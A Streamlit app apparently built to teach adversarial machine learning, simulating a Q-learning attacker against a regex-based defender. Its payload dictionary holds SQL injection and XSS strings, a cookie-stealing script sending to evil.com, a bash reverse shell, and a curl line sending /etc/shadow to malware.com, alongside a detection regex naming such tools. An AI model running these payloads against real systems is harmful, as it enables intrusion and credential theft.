import streamlit as st
import numpy as np
import pandas as pd
import random
import re
import time

# ==========================================
# 1. PAGE CONFIGURATION & UI SETUP
# ==========================================
st.set_page_config(
    page_title="AI Cyber Sandbox | RL vs. Heuristics", 
    page_icon="🛡️", 
    layout="wide",
    initial_sidebar_state="expanded"
)

# Custom CSS for a sleek dashboard feel
st.markdown("""
    <style>
    .metric-card { background-color: #1E1E1E; padding: 15px; border-radius: 10px; border: 1px solid #333; }
    .stProgress > div > div > div > div { background-color: #4CAF50; }
    </style>
""", unsafe_allow_html=True)

st.title("🛡️ Autonomous Cyber Sandbox")
st.markdown("*A live Adversarial Machine Learning simulation: Q-Learning Attacker vs. Adaptive Signature Defender.*")

# ==========================================
# 2. THREAT INTELLIGENCE (Payload Arsenal)
# ==========================================
ATTACKS = {
    "SQL Injection": [
        "' OR 1=1 --", 
        "admin'#", 
        "' UNION SELECT username, password FROM users--",
        "'; EXEC xp_cmdshell('net user')--"
    ],
    "Cross-Site Scripting (XSS)": [
        "<script>fetch('http://evil.com/steal?c='+document.cookie)</script>",
        "<img src=x onerror='alert(document.domain)'>",
        "<svg/onload=eval(atob('YWxlcnQoMSk='))>" 
    ],
    "Advanced OS Command": [
        "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1", 
        "python -c 'import os;os.system(\"/bin/sh\")'", 
        "find / -perm -u=s -type f 2>/dev/null", 
        "curl http://malware.com/`cat /etc/shadow | base64`"
    ]
}
MUTATIONS = ["RAW_TEXT", "UPPERCASE", "HEX_ENCODE", "SPACE_INJECTION"]

# ==========================================
# 3. AI SYSTEM ARCHITECTURE (Session State)
# ==========================================
def initialize_ai_systems():
    """Initializes the Neural weights and Memory states if they don't exist."""
    if 'q_table' not in st.session_state:
        # Attacker Brain: 3 Attack Types x 4 Mutation Strategies
        st.session_state.q_table = np.zeros((len(ATTACKS), len(MUTATIONS)))
        st.session_state.epsilon = 1.0  # Starts with 100% exploration
        
        # Defender Brain: Armor rating for [SQLi, XSS, OS_Cmd]
        st.session_state.defense_weights = np.array([0.3, 0.3, 0.3]) 
        
        # Logging & Metrics
        st.session_state.history = []
        st.session_state.round_counter = 0

initialize_ai_systems()

# ==========================================
# 4. SIDEBAR COMMAND CENTER
# ==========================================
with st.sidebar:
    st.header("⚙️ Simulation Engine")
    target_rounds = st.number_input("Simulation Epochs (Rounds)", min_value=10, max_value=1000, value=150, step=10)
    sim_speed = st.slider("Render Speed (Seconds/Tick)", 0.0, 0.5, 0.05, format="%.2f")
    
    st.markdown("---")
    start_sim = st.button("🚀 EXECUTE ATTACK SEQUENCE", type="primary", use_container_width=True)
    if st.button("🗑️ Reset Neural Weights", use_container_width=True):
        for key in list(st.session_state.keys()):
            del st.session_state[key]
        st.rerun()

# ==========================================
# 5. THE CORE ENGINE LOOP
# ==========================================
def run_adversarial_epoch():
    st.session_state.round_counter += 1
    
    # --- A. ATTACKER LOGIC (Reinforcement Learning) ---
    # Epsilon-Greedy Strategy: Explore vs. Exploit
    if random.uniform(0, 1) < st.session_state.epsilon:
        a_idx = random.randint(0, len(ATTACKS)-1)
        m_idx = random.randint(0, len(MUTATIONS)-1)
    else:
        a_idx = np.argmax(np.max(st.session_state.q_table, axis=1))
        m_idx = np.argmax(st.session_state.q_table[a_idx])
    
    # Generate and Mutate Payload
    attack_category = list(ATTACKS.keys())[a_idx]
    raw_payload = random.choice(ATTACKS[attack_category])
    
    if m_idx == 1: mutated_payload = raw_payload.upper()
    elif m_idx == 2: mutated_payload = raw_payload.replace("<", "%3C").replace(">", "%3E").replace("'", "%27")
    elif m_idx == 3: mutated_payload = raw_payload.replace(" ", "   ")
    else: mutated_payload = raw_payload

    # --- B. DEFENDER LOGIC (Adaptive Heuristics) ---
    risk_score = 0.0
    # Advanced regex looking for modern exploitation signatures
    threat_signatures = r"(dev/tcp|bin/sh|base64|curl|wget|chmod|UNION|SELECT|xp_cmdshell|<script>|onerror|eval|%3C|%3E)"
    
    if re.search(threat_signatures, mutated_payload, re.IGNORECASE):
        risk_score = st.session_state.defense_weights[a_idx]
    
    # Dynamic Thresholding
    outcome = "BLOCKED" if risk_score > random.uniform(0.15, 0.55) else "BYPASSED"

    # --- C. REWARD CALCULATION & MODEL UPDATES ---
    reward = 15.0 if outcome == "BYPASSED" else -5.0
    
    # Update Q-Table (Bellman Equation simplified)
    old_q = st.session_state.q_table[a_idx, m_idx]
    st.session_state.q_table[a_idx, m_idx] = old_q + 0.15 * (reward - old_q)
    
    # Decay exploration (The attacker gets "smarter" and stops guessing)
    st.session_state.epsilon = max(0.05, st.session_state.epsilon - 0.005)
    
    # Update Defender Weights
    if outcome == "BYPASSED":
        st.session_state.defense_weights[a_idx] = min(1.0, st.session_state.defense_weights[a_idx] + 0.08)
    else:
        st.session_state.defense_weights[a_idx] = max(0.1, st.session_state.defense_weights[a_idx] - 0.002)

    # --- D. TELEMETRY LOGGING ---
    st.session_state.history.append({
        "Epoch": st.session_state.round_counter,
        "Category": attack_category,
        "Mutation": MUTATIONS[m_idx],
        "Payload": mutated_payload,
        "Status": outcome,
        "Global_Armor": np.mean(st.session_state.defense_weights),
        "Bypass_Flag": 1 if outcome == "BYPASSED" else 0
    })

# ==========================================
# 6. DYNAMIC UI RENDERING
# ==========================================
# Create empty UI containers that we will overwrite in the loop
metrics_container = st.empty()
chart_container = st.empty()
log_container = st.empty()

if start_sim:
    for _ in range(target_rounds):
        run_adversarial_epoch()
        df = pd.DataFrame(st.session_state.history)
        
        # Calculate Rolling Metrics
        df['Attacker_Evasion_Rate'] = df['Bypass_Flag'].rolling(window=15, min_periods=1).mean() * 100
        current_armor = int(np.mean(st.session_state.defense_weights) * 100)
        total_bypasses = df['Bypass_Flag'].sum()
        total_blocks = len(df) - total_bypasses
        
        # 1. Update Metrics
        with metrics_container.container():
            col1, col2, col3, col4 = st.columns(4)
            col1.metric("Epoch (Round)", st.session_state.round_counter)
            col2.metric("Shield Integrity 🛡️", f"{current_armor}%")
            col3.metric("Threats Neutralized 🚫", total_blocks)
            col4.metric("System Compromises 💥", total_bypasses, delta_color="inverse")
            st.progress(current_armor / 100.0)

        # 2. Update Charts
        with chart_container.container():
            st.markdown("### 📈 Live Machine Learning Trajectory")
            chart_df = df.set_index("Epoch")[['Attacker_Evasion_Rate', 'Global_Armor']]
            chart_df['Global_Armor'] *= 100 # Normalize to percentage
            st.line_chart(chart_df, color=["#FF4B4B", "#00D4FF"]) # Red for attack, Blue for defense

        # 3. Update Packet Logs
        with log_container.container():
            st.markdown("### 🕵️ Real-Time Packet Capture (PCAP)")
            display_df = df.tail(6).sort_values(by="Epoch", ascending=False)
            
            # Apply color coding to the dataframe using Streamlit's native styling
            def color_status(val):
                color = '#ff4b4b' if val == 'BYPASSED' else '#00d4ff'
                return f'color: {color}; font-weight: bold;'
            
            styled_df = display_df[['Epoch', 'Category', 'Mutation', 'Payload', 'Status']].style.map(color_status, subset=['Status'])
            st.dataframe(styled_df, use_container_width=True, hide_index=True)
            
        time.sleep(sim_speed)
    
    st.success("✅ Simulation Sequence Terminated Successfully.")